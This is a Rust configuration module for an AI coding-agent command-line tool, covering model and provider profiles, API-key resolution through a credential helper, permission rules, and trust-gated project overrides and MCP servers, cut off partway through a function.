use anyhow::Result;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::path::PathBuf;

use crate::command_sandbox::BashFilesystemPolicy;
use crate::cost::ModelPricing;
use crate::permissions::PermissionMode;
use crate::sandbox::NativeToolFilesystemPolicy;

mod trust;

pub use trust::ProjectTrust;

/// An API key used to authenticate with Anthropic.
#[derive(Clone)]
pub struct AnthropicApiKey(String);

macro_rules! redacted_debug {
    ($($name:ty),+ $(,)?) => {
        $(impl std::fmt::Debug for $name {
            fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
                f.write_str(concat!(stringify!($name), "([redacted])"))
            }
        })+
    };
}

redacted_debug!(Config, ProviderConfig, ResolvedModel);

impl std::fmt::Debug for AnthropicApiKey {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str("AnthropicApiKey([redacted])")
    }
}

impl AnthropicApiKey {
    pub fn new(key: String) -> Self {
        Self(key)
    }

    pub fn expose(&self) -> &str {
        &self.0
    }
}

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq, Default)]
#[serde(rename_all = "snake_case")]
pub enum OpenAIProtocol {
    #[default]
    ChatCompletions,
    /// OpenRouter Chat Completions extensions, including through a proxy.
    #[serde(rename = "openrouter")]
    OpenRouter,
    Responses,
}

#[derive(Debug, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum ProviderKind {
    Anthropic,
    Openai,
}

#[derive(Clone, Serialize, Deserialize)]
pub struct ProviderConfig {
    #[serde(default)]
    pub timeouts: crate::api::RequestTimeouts,
    #[serde(rename = "type")]
    pub kind: ProviderKind,
    #[serde(default)]
    pub base_url: Option<String>,
    #[serde(default)]
    pub name: Option<String>,
    #[serde(default)]
    pub protocol: OpenAIProtocol,
    #[serde(default)]
    pub api_key: Option<String>,
    #[serde(default)]
    pub api_key_env: Option<String>,
    #[serde(default)]
    pub api_key_cmd: Option<String>,
    /// Ask compatible APIs to cache the stable prompt prefix across turns.
    #[serde(default)]
    pub prompt_caching: bool,
    /// Replay assistant reasoning using the compatible reasoning_content field.
    #[serde(default)]
    pub replay_reasoning_content: bool,
    /// Accept a clean SSE EOF even when a compatible endpoint omits both a
    /// finish reason and the `[DONE]` marker. Strict by default because EOF
    /// alone cannot prove that a response was complete.
    #[serde(default)]
    pub allow_eof_without_finish_reason: bool,
}

#[derive(Debug, Default, Clone, Copy, Serialize, Deserialize, PartialEq, Eq)]
#[serde(rename_all = "lowercase")]
pub enum ToolDiscovery {
    #[default]
    Auto,
    Eager,
    Deferred,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ModelProfile {
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub tool_discovery: Option<ToolDiscovery>,
    pub provider: String,
    pub model: String,
    #[serde(default)]
    pub display_name: Option<String>,
    #[serde(default)]
    pub reasoning_effort: Option<String>,
    /// Override the built-in context window for this provider/model profile.
    #[serde(default)]
    pub context_window: Option<usize>,
    /// Override built-in pricing in USD per million tokens.
    #[serde(default)]
    pub pricing: Option<ModelPricing>,
}

/// Credential-free provider/model identity persisted with each session.
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Eq)]
pub struct ModelBinding {
    #[serde(default)]
    pub timeouts: crate::api::RequestTimeouts,
    pub profile: String,
    pub display_name: String,
    pub provider: String,
    pub provider_kind: ProviderKind,
    pub provider_name: String,
    pub model: String,
    pub base_url: Option<String>,
    pub protocol: OpenAIProtocol,
    pub api_key_env: String,
    pub reasoning_effort: Option<String>,
    #[serde(default)]
    pub prompt_caching: bool,
    #[serde(default)]
    pub replay_reasoning_content: bool,
    #[serde(default)]
    pub allow_eof_without_finish_reason: bool,
}

#[derive(Clone)]
pub struct ResolvedModel {
    pub binding: ModelBinding,
    pub metadata: crate::model::ModelMetadata,
    /// A configured context window always wins over provider discovery.
    pub context_window_override: Option<usize>,
    pub api_key: Option<String>,
    pub api_key_cmd: Option<String>,
}

/// Upper bound on a credential command. Secret managers that wait for an
/// interactive unlock would otherwise block startup indefinitely.
const CREDENTIAL_COMMAND_TIMEOUT: std::time::Duration = std::time::Duration::from_secs(30);

/// Run an `api_key_cmd` through the platform shell with closed stdin and a
/// deadline, returning trimmed stdout.
fn run_credential_command(
    command: &str,
    timeout: std::time::Duration,
) -> std::result::Result<String, String> {
    use std::process::{Command, Stdio};

    #[cfg(windows)]
    let mut process = {
        let mut process = Command::new("cmd");
        process.args(["/D", "/C", command]);
        process
    };
    #[cfg(not(windows))]
    let mut process = {
        let mut process = Command::new("sh");
        process.args(["-c", command]);
        process
    };
    let mut child = process
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::null())
        .spawn()
        .map_err(|error| format!("could not start credential helper: {error}"))?;

    let deadline = std::time::Instant::now() + timeout;
    loop {
        match child.try_wait() {
            Ok(Some(_)) => break,
            Ok(None) if std::time::Instant::now() < deadline => {
                std::thread::sleep(std::time::Duration::from_millis(25));
            }
            Ok(None) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!(
                    "credential helper did not finish within {}s",
                    timeout.as_secs()
                ));
            }
            Err(error) => {
                let _ = child.kill();
                let _ = child.wait();
                return Err(format!("could not wait for credential helper: {error}"));
            }
        }
    }
    let output = child
        .wait_with_output()
        .map_err(|error| format!("could not read credential helper output: {error}"))?;
    if !output.status.success() {
        return Err(format!("credential helper exited with {}", output.status));
    }
    Ok(String::from_utf8_lossy(&output.stdout).trim().to_string())
}

impl ResolvedModel {
    pub fn resolve_api_key(&self) -> Option<String> {
        if let Some(key) = self.api_key.as_deref().filter(|key| !key.trim().is_empty()) {
            return Some(key.to_string());
        }
        if let Some(command) = self.api_key_cmd.as_deref() {
            match run_credential_command(command, CREDENTIAL_COMMAND_TIMEOUT) {
                Ok(key) if !key.is_empty() => return Some(key),
                Ok(_) => tracing::warn!(
                    "credential command for provider {} printed nothing; falling back to ${}",
                    self.binding.provider,
                    self.binding.api_key_env
                ),
                Err(error) => tracing::warn!(
                    "credential command for provider {} failed: {error}; falling back to ${}",
                    self.binding.provider,
                    self.binding.api_key_env
                ),
            }
        }
        std::env::var(&self.binding.api_key_env)
            .ok()
            .filter(|key| !key.trim().is_empty())
            .or_else(|| {
                let descriptor = crate::providers::for_binding(&self.binding)?;
                if self.binding.api_key_env == descriptor.api_key_env {
                    if let Some(key) = descriptor.environment_key() {
                        return Some(key);
                    }
                }
                if descriptor.auth == crate::providers::AuthFlow::None {
                    return None;
                }
                let credential_provider = descriptor.id;
                match crate::auth::read_provider_key(credential_provider) {
                    Ok(key) => key,
                    Err(error) => {
                        tracing::warn!(
                            "could not read saved {} credential: {error}",
                            credential_provider
                        );
                        None
                    }
                }
            })
    }

    pub fn requires_api_key(&self) -> bool {
        crate::providers::for_binding(&self.binding)
            .map(|descriptor| descriptor.requires_api_key)
            .unwrap_or(self.binding.provider_kind == ProviderKind::Anthropic)
    }
}

/// `[permissions]` rules. Each entry is `Tool` or `Tool(glob)`; see
/// `permissions::PermissionRule` for matching semantics.
#[derive(Debug, Clone, Default, Serialize, Deserialize, PartialEq)]
pub struct PermissionRulesConfig {
    #[serde(default)]
    pub allow: Vec<String>,
    #[serde(default)]
    pub deny: Vec<String>,
    #[serde(default)]
    pub ask: Vec<String>,
}

#[derive(Clone, Serialize, Deserialize)]
pub struct Config {
    /// Global-only release notifications and explicit self-update source.
    #[serde(default)]
    pub updates: crate::updates::UpdateConfig,
    /// Invocation-only state; never serialized into configuration or sessions.
    #[serde(skip)]
    pub config_source: Option<PathBuf>,
    #[serde(skip)]
    pub managed_read_only: bool,
    #[serde(skip)]
    pub(crate) objective_access: Option<crate::tools::ObjectiveAccess>,
    #[serde(skip)]
    pub transport_overrides: TransportOverrides,
    #[serde(default = "default_model")]
    pub model: String,

    /// Additional model IDs offered when creating a TUI session.
    #[serde(default)]
    pub models: Vec<String>,

    /// Named providers used by model profiles.
    #[serde(default)]
    pub providers: HashMap<String, ProviderConfig>,

    /// Named choices displayed by the TUI new-session picker.
    #[serde(default)]
    pub model_profiles: HashMap<String, ModelProfile>,

    /// Voice mode: push-to-talk transcription and spoken replies through
    /// configured commands. Global only; a project cannot name commands
    /// claux runs.
    #[serde(default)]
    pub voice: crate::voice::VoiceConfig,

    /// Default named profile for new sessions.
    #[serde(default)]
    pub default_profile: Option<String>,

    #[serde(default)]
    pub api_key: Option<String>,

    #[serde(default = "default_api_key_env")]
    pub api_key_env: String,

    #[serde(default)]
    pub api_key_cmd: Option<String>,

    #[serde(default)]
    pub permission_mode: PermissionMode,

    /// Filesystem containment for built-in Read/Write/Edit/Glob/Grep tools.
    /// Bash and MCP tools are governed by separate permission boundaries.
    #[serde(default)]
    pub native_tool_filesystem_policy: NativeToolFilesystemPolicy,

    /// Operating-system filesystem containment for Bash commands.
    #[serde(default)]
    pub bash_filesystem_policy: BashFilesystemPolicy,

    /// Allow, deny, and ask rules evaluated before `permission_mode`.
    #[serde(default)]
    pub permissions: PermissionRulesConfig,

    /// Remove `SSH_AUTH_SOCK` and `DOCKER_HOST` from the environment of
    /// Bash commands, hooks, and MCP servers. Provider credentials are
    /// always removed; this only controls the agent/daemon socket handles.
    #[serde(default = "default_strip_agent_sockets")]
    pub strip_agent_sockets: bool,

    #[serde(default)]
    pub environment: crate::command_sandbox::Environment,

    #[serde(default = "default_max_tokens")]
    pub max_tokens: u32,
    #[serde(default = "default_max_rounds")]
    pub max_rounds: u32,

    /// Auto-compact threshold (0.0-1.0). If conversation exceeds this
    /// fraction of the context window, auto-compact before next request.
    /// Set to 0.0 to disable auto-compact.
    #[serde(default = "default_auto_compact_threshold")]
    pub auto_compact_threshold: f64,

    /// OpenAI-compatible endpoint (e.g. "http://localhost:11434/v1")
    #[serde(default)]
    pub openai_base_url: Option<String>,

    /// API key for the OpenAI-compatible endpoint
    #[serde(default)]
    pub openai_api_key: Option<String>,

    /// Environment variable containing the OpenAI-compatible API key
    #[serde(default = "default_openai_api_key_env")]
    pub openai_api_key_env: String,

    /// Shell command that returns the OpenAI-compatible API key
    #[serde(default)]
    pub openai_api_key_cmd: Option<String>,

    /// Wire protocol used by the OpenAI provider.
    #[serde(default)]
    pub openai_protocol: OpenAIProtocol,

    /// Optional reasoning effort for OpenAI-compatible APIs.
    #[serde(default)]
    pub openai_reasoning_effort: Option<String>,

    /// Legacy equivalent of providers.<name>.allow_eof_without_finish_reason.
    #[serde(default)]
    pub openai_allow_eof_without_finish_reason: bool,
    /// Legacy equivalent of providers.<name>.replay_reasoning_content.
    #[serde(default)]
    pub openai_replay_reasoning_content: bool,

    /// Per-model pricing overrides in USD per million tokens.
    #[serde(default)]
    pub model_pricing: std::collections::HashMap<String, ModelPricing>,

    /// Display name for the provider (e.g. "ollama", "openai", "lmstudio")
    #[serde(default)]
    pub openai_provider_name: Option<String>,

    /// Plugin configuration
    #[serde(default)]
    pub plugins: Vec<PluginConfig>,

    /// Default directory for model-authored MCP servers, relative to the project.
    #[serde(default = "default_generated_mcp_dir")]
    pub generated_mcp_dir: PathBuf,

    /// MCP schema visibility. Named profiles can override this default.
    #[serde(default)]
    pub tool_discovery: ToolDiscovery,

    /// MCP server configuration
    #[serde(default)]
    pub mcp_servers: Vec<McpServerConfig>,

    /// Project directories whose local configuration and MCP servers are
    /// explicitly trusted. This field is read only from the global config.
    #[serde(default)]
    pub trusted_projects: Vec<PathBuf>,

    /// Resolved trust for the current working directory. Runtime-only.
    #[serde(skip)]
    pub project_trust: Option<ProjectTrust>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct McpServerConfig {
    #[serde(default)]
    pub timeout_seconds: Option<u64>,
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub env: std::collections::HashMap<String, String>,
}

/// The .mcp.json format matching Claude Code's schema.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct McpJsonConfig {
    #[serde(rename = "mcpServers")]
    pub mcp_servers: std::collections::HashMap<String, McpJsonServerEntry>,
}

/// A single server entry in .mcp.json (name comes from the key).
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct McpJsonServerEntry {
    #[serde(default)]
    pub timeout_seconds: Option<u64>,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub env: std::collections::HashMap<String, String>,
}

impl McpJsonServerEntry {
    pub fn into_server_config(self, name: String) -> McpServerConfig {
        McpServerConfig {
            timeout_seconds: self.timeout_seconds,
            name,
            command: self.command,
            args: self.args,
            env: self.env,
        }
    }
}

/// Load MCP servers from .mcp.json in the current directory (CC format).
pub fn load_mcp_json(trust: &ProjectTrust) -> Vec<McpServerConfig> {
    if !trust.is_trusted() {
        return Vec::new();
    }

    let path = trust.project_file(".mcp.json");

    if !path.exists() {
        return Vec::new();
    }

    match std::fs::read_to_string(&path) {
        Ok(content) => match serde_json::from_str::<McpJsonConfig>(&content) {
            Ok(config) => config
                .mcp_servers
                .into_iter()
                .map(|(name, entry)| entry.into_server_config(name))
                .collect(),
            Err(e) => {
                tracing::warn!("Failed to parse .mcp.json: {e}");
                Vec::new()
            }
        },
        Err(e) => {
            tracing::warn!("Failed to read .mcp.json: {e}");
            Vec::new()
        }
    }
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct PluginConfig {
    pub name: String,
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default = "default_trigger")]
    pub trigger: HookTrigger,
}

#[allow(clippy::enum_variant_names)]
#[derive(Debug, Clone, Serialize, Deserialize, PartialEq, Default)]
#[serde(rename_all = "snake_case")]
pub enum HookTrigger {
    #[default]
    OnContextBuild,
    OnToolStart,
    OnToolComplete,
    OnSessionStart,
    /// Fires when an agent turn completes and control returns to the user.
    OnTurnEnd,
    /// Fires when the agent blocks on a user decision (a permission prompt).
    OnPermissionRequest,
    /// Fires before every tool call with the proposed decision; stdout may
    /// return `{"decision": "allow" | "deny" | "ask", "reason": "..."}`.
    OnPermissionCheck,
}

fn default_trigger() -> HookTrigger {
    HookTrigger::OnContextBuild
}

fn default_model() -> String {
    "claude-sonnet-5".to_string()
}

fn default_api_key_env() -> String {
    crate::providers::BuiltinProvider::Anthropic
        .descriptor()
        .api_key_env
        .to_string()
}

fn default_openai_api_key_env() -> String {
    crate::providers::BuiltinProvider::Openai
        .descriptor()
        .api_key_env
        .to_string()
}

fn default_max_tokens() -> u32 {
    16384
}

fn default_max_rounds() -> u32 {
    200
}

fn default_auto_compact_threshold() -> f64 {
    0.8 // 80% of context window
}

fn default_strip_agent_sockets() -> bool {
    true
}

#[derive(Clone, Debug, Default)]
pub struct TransportOverrides {
    pub base_url: Option<String>,
    pub protocol: Option<String>,
    pub reasoning_effort: Option<String>,
}

fn default_generated_mcp_dir() -> PathBuf {
    PathBuf::from(".claux/tools")
}

impl Default for Config {
    fn default() -> Self {
        Self {
            config_source: None,
            managed_read_only: false,
            objective_access: None,
            transport_overrides: TransportOverrides::default(),
            model: default_model(),
            models: Vec::new(),
            providers: HashMap::new(),
            voice: crate::voice::VoiceConfig::default(),
            updates: crate::updates::UpdateConfig::default(),
            model_profiles: HashMap::new(),
            default_profile: None,
            api_key: None,
            api_key_env: default_api_key_env(),
            api_key_cmd: None,
            permission_mode: PermissionMode::Default,
            native_tool_filesystem_policy: NativeToolFilesystemPolicy::default(),
            bash_filesystem_policy: BashFilesystemPolicy::default(),
            permissions: PermissionRulesConfig::default(),
            strip_agent_sockets: default_strip_agent_sockets(),
            environment: Default::default(),
            max_tokens: default_max_tokens(),
            max_rounds: default_max_rounds(),
            auto_compact_threshold: default_auto_compact_threshold(),
            openai_base_url: None,
            openai_api_key: None,
            openai_api_key_env: default_openai_api_key_env(),
            openai_api_key_cmd: None,
            openai_protocol: OpenAIProtocol::default(),
            openai_reasoning_effort: None,
            openai_allow_eof_without_finish_reason: false,
            openai_replay_reasoning_content: false,
            model_pricing: std::collections::HashMap::new(),
            openai_provider_name: None,
            plugins: Vec::new(),
            tool_discovery: ToolDiscovery::default(),
            mcp_servers: Vec::new(),
            generated_mcp_dir: default_generated_mcp_dir(),
            trusted_projects: Vec::new(),
            project_trust: None,
        }
    }
}

impl Config {
    /// Models available for new TUI sessions, with the default first.
    pub fn available_models(&self) -> Vec<String> {
        let mut models = Vec::with_capacity(self.models.len() + 1);
        for model in std::iter::once(&self.model).chain(&self.models) {
            let model = model.trim();
            if !model.is_empty() && !models.iter().any(|existing| existing == model) {
                models.push(model.to_string());
            }
        }
        models
    }

    /// Resolve every selectable model, putting the configured default first.
    pub fn selectable_models(&self) -> Result<Vec<ResolvedModel>> {
        if self.model_profiles.is_empty() {
            return self
                .available_models()
                .into_iter()
                .map(|model| self.resolve_legacy_model(&model))
                .collect();
        }

        let mut names = self.model_profiles.keys().cloned().collect::<Vec<_>>();
        names.sort();
        if let Some(default) = self.default_profile.as_deref() {
            if !self.model_profiles.contains_key(default) {
                anyhow::bail!("default_profile '{default}' is not defined in model_profiles");
            }
            names.retain(|name| name != default);
            names.insert(0, default.to_string());
        }
        names
            .into_iter()
            .map(|name| self.resolve_profile(&name))
            .collect()
    }

    pub fn default_resolved_model(&self) -> Result<ResolvedModel> {
        self.selectable_models()?
            .into_iter()
            .next()
            .ok_or_else(|| anyhow::anyhow!("no models configured"))
    }

    /// Resolve a profile name first, then an exact configured model ID.
    pub fn resolve_model(&self, name_or_model: &str) -> Result<ResolvedModel> {
        if self.model_profiles.contains_key(name_or_model) {
            return self.resolve_profile(name_or_model);
        }
        let matches = self
            .selectable_models()?
            .into_iter()
            .filter(|resolved| resolved.binding.model == name_or_model)
            .collect::<Vec<_>>();
        match matches.as_slice() {
            [resolved] => Ok(resolved.clone()),
            [] if self.model_profiles.is_empty() => self.resolve_legacy_model(name_or_model),
            [] => anyhow::bail!(
                "model/profile '{name_or_model}' is not configured; choose one of: {}",
                self.model_profiles
                    .keys()
                    .cloned()
                    .collect::<Vec<_>>()
                    .join(", ")
            ),
            _ => anyhow::bail!(
                "model ID '{name_or_model}' is configured by multiple profiles; use a profile name"
            ),
        }
    }

    pub fn resolve_binding(&self, binding: &ModelBinding) -> Result<ResolvedModel> {
        self.resolve_resume_binding(binding, false)
    }

    pub fn resolve_resume_binding(
        &self,
        binding: &ModelBinding,
        accept_change: bool,
    ) -> Result<ResolvedModel> {
        let resolved = if binding.provider == "legacy"
            && binding.profile == format!("legacy:{}", binding.model)
        {
            self.resolve_legacy_model(&binding.model)?
        } else {
            let provider = self.providers.get(&binding.provider).ok_or_else(|| {
                anyhow::anyhow!(
                    "session provider '{}' no longer exists; restore it or select another model",
                    binding.provider
                )
            })?;
            anyhow::ensure!(
                provider.kind == binding.provider_kind,
                "session provider '{}' changed type; select a model explicitly",
                binding.provider
            );
            let profile = self.model_profiles.get(&binding.profile).ok_or_else(|| {
                anyhow::anyhow!("session model profile '{}' no longer exists; restore it or select another model", binding.profile)
            })?;
            anyhow::ensure!(
                profile.provider == binding.provider && profile.model == binding.model,
                "session model profile '{}' changed provider or model; select a model explicitly",
                binding.profile
            );
            self.resolve_profile(&binding.profile)?
        };
        anyhow::ensure!(
            accept_change || (resolved.binding.base_url == binding.base_url && resolved.binding.protocol == binding.protocol),
            "Endpoint or protocol changed for profile '{}'. Restore its settings or review the new destination and run claux --resume <ID> --accept-endpoint-change to share history with it.",
            binding.profile
        );
        if resolved.binding != *binding {
            tracing::warn!(profile = %binding.profile, "Session binding updated from current configuration");
        }
        Ok(resolved)
    }

    fn resolve_profile(&self, name: &str) -> Result<ResolvedModel> {
        let profile = self
            .model_profiles
            .get(name)
            .ok_or_else(|| anyhow::anyhow!("model profile '{name}' is not configured"))?;
        let provider = self.providers.get(&profile.provider).ok_or_else(|| {
            anyhow::anyhow!(
                "model profile '{name}' references missing provider '{}'",
                profile.provider
            )
        })?;
        let descriptor = crate::providers::identify(
            provider.kind,
            provider.name.as_deref().unwrap_or(&profile.provider),
            &profile.provider,
            provider.base_url.as_deref(),
        );
        let default_env =
            descriptor
                .map(|p| p.api_key_env)
                .unwrap_or_else(|| match provider.kind {
                    ProviderKind::Anthropic => {
                        crate::providers::BuiltinProvider::Anthropic
                            .descriptor()
                            .api_key_env
                    }
                    ProviderKind::Openai => {
                        crate::providers::BuiltinProvider::Openai
                            .descriptor()
                            .api_key_env
                    }
                });
        let base_url = match provider.kind {
            // Anthropic-compatible gateways may expose the Messages API at a
            // custom root. A missing URL retains the official Anthropic API.
            ProviderKind::Anthropic => provider.base_url.clone(),
            ProviderKind::Openai => Some(provider.base_url.clone().ok_or_else(|| {
                anyhow::anyhow!("provider '{}' is missing base_url", profile.provider)
            })?),
        };
        Ok(self.apply_transport_overrides(ResolvedModel {
            binding: ModelBinding {
                timeouts: provider.timeouts,
                profile: name.to_string(),
                display_name: profile
                    .display_name
                    .clone()
                    .unwrap_or_else(|| profile.model.clone()),
                provider: profile.provider.clone(),
                provider_kind: provider.kind,
                provider_name: provider
                    .name
                    .clone()
                    .unwrap_or_else(|| profile.provider.clone()),
                model: profile.model.clone(),
                base_url,
                protocol: provider.protocol,
                api_key_env: provider
                    .api_key_env
                    .clone()
                    .unwrap_or_else(|| default_env.to_string()),
                reasoning_effort: profile.reasoning_effort.clone(),
                prompt_caching: provider.prompt_caching,
                replay_reasoning_content: provider.replay_reasoning_content,
                allow_eof_without_finish_reason: provider.allow_eof_without_finish_reason,
            },
            metadata: self.resolve_metadata(Some(profile), &profile.model),
            context_window_override: profile.context_window.filter(|window| *window > 0),
            api_key: provider.api_key.clone(),
            api_key_cmd: provider.api_key_cmd.clone(),
        }))
    }

    fn resolve_legacy_model(&self, model: &str) -> Result<ResolvedModel> {
        let (provider_kind, provider, provider_name, base_url, protocol, key_env, key, key_cmd) =
            if let Some(base_url) = self.openai_base_url.clone() {
                (
                    ProviderKind::Openai,
                    "legacy".to_string(),
                    self.openai_provider_name
                        .clone()
                        .unwrap_or_else(|| "openai".to_string()),
                    Some(base_url),
                    self.openai_protocol,
                    self.openai_api_key_env.clone(),
                    self.openai_api_key.clone(),
                    self.openai_api_key_cmd.clone(),
                )
            } else {
                (
                    ProviderKind::Anthropic,
                    "legacy".to_string(),
                    "anthropic".to_string(),
                    None,
                    OpenAIProtocol::ChatCompletions,
                    self.api_key_env.clone(),
                    self.api_key.clone(),
                    self.api_key_cmd.clone(),
                )
            };
        Ok(self.apply_transport_overrides(ResolvedModel {
            binding: ModelBinding {
                timeouts: Default::default(),
                profile: format!("legacy:{model}"),
                display_name: model.to_string(),
                provider,
                provider_kind,
                provider_name,
                model: model.to_string(),
                base_url,
                protocol,
                api_key_env: key_env,
                reasoning_effort: self.openai_reasoning_effort.clone(),
                prompt_caching: false,
                replay_reasoning_content: self.openai_replay_reasoning_content,
                allow_eof_without_finish_reason: self.openai_allow_eof_without_finish_reason,
            },
            metadata: self.resolve_metadata(None, model),
            context_window_override: None,
            api_key: key,
            api_key_cmd: key_cmd,
        }))
    }

    fn apply_transport_overrides(&self, mut resolved: ResolvedModel) -> ResolvedModel {
        let overrides = &self.transport_overrides;
        if let Some(url) = &overrides.base_url {
            resolved.binding.base_url = Some(url.clone());
        }
        if let Some(protocol) = &overrides.protocol {
            match protocol.as_str() {
                "anthropic" => resolved.binding.provider_kind = ProviderKind::Anthropic,
                "responses" => {
                    resolved.binding.provider_kind = ProviderKind::Openai;
                    resolved.binding.protocol = OpenAIProtocol::Responses;
                }
                "chat_completions" => {
                    resolved.binding.provider_kind = ProviderKind::Openai;
                    resolved.binding.protocol = OpenAIProtocol::ChatCompletions;
                }
                "openrouter" => {
                    resolved.binding.provider_kind = ProviderKind::Openai;
                    resolved.binding.protocol = OpenAIProtocol::OpenRouter;
                }
                _ => unreachable!("CLI validates protocols"),
            }
        }
        if let Some(effort) = &overrides.reasoning_effort {
            resolved.binding.reasoning_effort = Some(effort.clone());
        }
        resolved
    }

    fn resolve_metadata(
        &self,
        profile: Option<&ModelProfile>,
        model: &str,
    ) -> crate::model::ModelMetadata {
        let legacy_pricing = self.model_pricing.get(model).copied();
        crate::model::built_in_metadata(model).with_overrides(
            profile.and_then(|profile| profile.context_window),
            profile
                .and_then(|profile| profile.pricing)
                .or(legacy_pricing),
        )
    }

    /// Whether the current project is trusted. Falls back to `false` (the
    /// fail-closed default) when trust has not been resolved, which only
    /// happens for configs built outside `Config::load`.
    pub fn is_project_trusted(&self) -> bool {
        self.project_trust
            .as_ref()
            .map(ProjectTrust::is_trusted)
            .unwrap_or(false)
    }

    /// Parse the configured permission rules, naming the first invalid one.
    pub fn permission_rules(&self) -> Result<crate::permissions::PermissionRules> {
        crate::permissions::PermissionRules::parse(
            &self.permissions.allow,
            &self.permissions.deny,
            &self.permissions.ask,
        )
        .map_err(|error| anyhow::anyhow!("invalid [permissions] entry: {error}"))
    }

    /// Every environment variable name this configuration may read a
    /// credential from. Agent-spawned children must never inherit them.
    pub fn sensitive_environment_names(&self) -> Vec<String> {
        let mut names: Vec<String> = self
            .providers
            .values()
            .filter_map(|provider| provider.api_key_env.clone())
            .collect();
        names.push(self.api_key_env.clone());
        names.push(self.openai_api_key_env.clone());
        names.retain(|name| !name.trim().is_empty());
        names.sort();
        names.dedup();
        names
    }

    pub fn load(
        force_project_trust: bool,
        explicit_path: Option<&std::path::Path>,
    ) -> Result<Self> {
        let global_path = explicit_path
            .map(std::path::Path::to_path_buf)
            .unwrap_or_else(Self::global_path);

        let mut config = if explicit_path.is_some() || global_path.exists() {
            let text = std::fs::read_to_string(&global_path)?;
            parse_config(&text, &global_path)?
        } else {
            Self::default()
        };

        let trust = ProjectTrust::resolve(force_project_trust, &config.trusted_projects);

        // Layer project config on top
        let project_path = trust.project_file(".claux.toml");
        if project_path.exists() {
            let text = std::fs::read_to_string(&project_path)?;
            let project: toml::Value = parse_config(&text, &project_path)?;
            apply_project_overrides(&mut config, &project, trust.is_trusted());
        }
        config.project_trust = Some(trust);

        // Fail loudly on a malformed rule: a silently skipped deny rule
        // would be a security regression.
        config.permission_rules()?;
        Ok(config)
    }

    pub fn global_path() -> PathBuf {
        dirs::config_dir()
            .unwrap_or_else(|| PathBuf::from("."))
            .join("claux")
            .join("config.toml")
    }
}

// TOML errors include the original line and sometimes the offending value.
fn parse_config<T: serde::de::DeserializeOwned>(text: &str, path: &std::path::Path) -> Result<T> {
    toml::from_str(text).map_err(|error| {
        let location = error
            .span()
            .and_then(|span| text.get(..span.start))
            .map(|prefix| {
                let line = prefix.lines().count()
                    + usize::from(prefix.is_empty() || prefix.ends_with('\n'));
                let column = prefix
                    .rsplit('\n')
                    .next()
                    .unwrap_or_default()
                    .chars()
                    .count()
                    + 1;
                format!(" at line {line}, column {column}")
            })
            .unwrap_or_default();
        anyhow::anyhow!(
            "Invalid configuration in {}{location}. Check TOML syntax and field types.",
            path.display()
        )
    })
}

fn apply_project_overrides(config: &mut Config, project: &toml::Value, trusted: bool) {
    if let Some(env) = project.get("environment") {
        config.environment.restrict(env, trusted);
    }
    if trusted {
        if let Some(directory) = project
            .get("generated_mcp_dir")
            .and_then(|value| value.as_str())
        {
            config.generated_mcp_dir = PathBuf::from(directory);
        }
    }

    if let Some(model) = project.get("model").and_then(|v| v.as_str()) {
        if config.model_profiles.is_empty() {
            config.model = model.to_string();
        } else if config.model_profiles.contains_key(model) {
            config.default_profile = Some(model.to_string());
        } else {
            let matches = config
                .model_profiles
                .iter()
                .filter(|(_, profile)| profile.model == model)
                .map(|(name, _)| name)
                .collect::<Vec<_>>();
            if let [name] = matches.as_slice() {
                config.default_profile = Some((*name).clone());
            } else {
                tracing::warn!(
                    "Ignoring project model={model:?}: use a unique configured model profile"
                );
            }
        }
    }
    if let Some(mode) = project.get("permission_mode").and_then(|v| v.as_str()) {
        if let Ok(requested) =
            serde_json::from_value::<PermissionMode>(serde_json::Value::String(mode.to_string()))
        {
            if trust::permits_permission_override(config.permission_mode, requested, trusted) {
                config.permission_mode = requested;
            } else {
                tracing::warn!(
                    "Ignoring project permission_mode={mode:?}: it would loosen the global policy; \
                     pass --trust-project or add this directory to trusted_projects"
                );
            }
        }
    }
    if let Some(policy) = project
        .get("native_tool_filesystem_policy")
        .and_then(|value| value.as_str())
    {
        if let Ok(requested) = serde_json::from_value::<NativeToolFilesystemPolicy>(
            serde_json::Value::String(policy.to_string()),
        ) {
            if config
                .native_tool_filesystem_policy
                .permits_project_override(requested, trusted)
            {
                config.native_tool_filesystem_policy = requested;
            } else {
                tracing::warn!(
                    "Ignoring project native_tool_filesystem_policy={policy:?}: it would loosen \
                     the global policy; pass --trust-project or add this directory to \
                     trusted_projects"
                );
            }
        }
    }
    if let Some(permissions) = project
        .get("permissions")
        .and_then(|value| value.as_table())
    {
        let list = |key: &str| -> Vec<String> {
            permissions
                .get(key)
                .and_then(|value| value.as_array())
                .map(|items| {
                    items
                        .iter()
                        .filter_map(|item| item.as_str().map(str::to_string))
                        .collect()
                })
                .unwrap_or_default()
        };
        // Deny and ask rules only tighten, so any project may add them.
        config.permissions.deny.extend(list("deny"));
        config.permissions.ask.extend(list("ask"));
        let allow = list("allow");
        if !allow.is_empty() {
            if trusted {
                config.permissions.allow.extend(allow);
            } else {
                tracing::warn!(
                    "Ignoring project permissions.allow: it would loosen the global policy; \
                     pass --trust-project or add this directory to trusted_projects"
                );
            }
        }
    }
    if let Some(strip) = project
        .get("strip_agent_sockets")
        .and_then(|value| value.as_bool())
    {
        config.strip_agent_sockets |= strip;
    }
    if let Some(policy) = project
        .get("bash_filesystem_policy")
        .and_then(|value| value.as_str())
    {
        if let Ok(requested) = serde_json::from_value::<BashFilesystemPolicy>(
            serde_json::Value::String(policy.to_string()),
        ) {
            if config
                .bash_filesystem_policy
